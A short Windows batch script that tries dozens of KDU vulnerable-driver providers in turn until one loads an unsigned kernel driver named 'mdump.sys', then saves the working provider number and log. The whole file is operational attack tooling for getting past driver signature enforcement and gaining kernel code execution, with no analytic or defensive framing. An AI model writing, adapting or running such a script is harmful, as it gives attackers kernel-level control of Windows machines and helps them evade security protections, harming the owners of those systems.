@echo off
rem sweep-providers.cmd -- try every KDU provider until one maps mdump.sys
setlocal enabledelayedexpansion
cd /d "%~dp0"
del /f /q "C:\ProgramData\kmaplog.txt" >nul 2>&1

set OK=0
for %%P in (2 3 4 5 7 8 9 10 12 13 15 16 17 18 19 20 21 22 23 24 25 27 28 29 31 32 34 35 36 37 38 39 40 41 42 43 44 45 46 47 49 50 51 52 53 54 56 57 58 59 60 61 63 64 66 67) do (
    if !OK!==0 (
        "%KDU%" >nul 2>&1
        "kdu.exe" -prv %%P -scv 1 -map "mdump.sys" >"%TEMP%\kdusweep.txt" 2>&1
        findstr /C:"Shellcode result: NTSTATUS (0x0)" "%TEMP%\kdusweep.txt" >nul
        if !errorlevel!==0 (
            echo [OK] provider %%P
            echo %%P > kdu_prv.txt
            copy /y "%TEMP%\kdusweep.txt" kdu_ok.txt >nul
            set OK=1
        ) else (
            set /a res=0
            for /f "tokens=2 delims=:(" %%A in ('findstr /C:"NTSTATUS" "%TEMP%\kdusweep.txt"') do set res=%%A
            echo [--] provider %%P failed !res!
        )
    )
)

if !OK!==0 (
    echo [FAIL] no provider worked
    exit /b 1
)
echo [DONE] provider written to kdu_prv.txt
endlocal
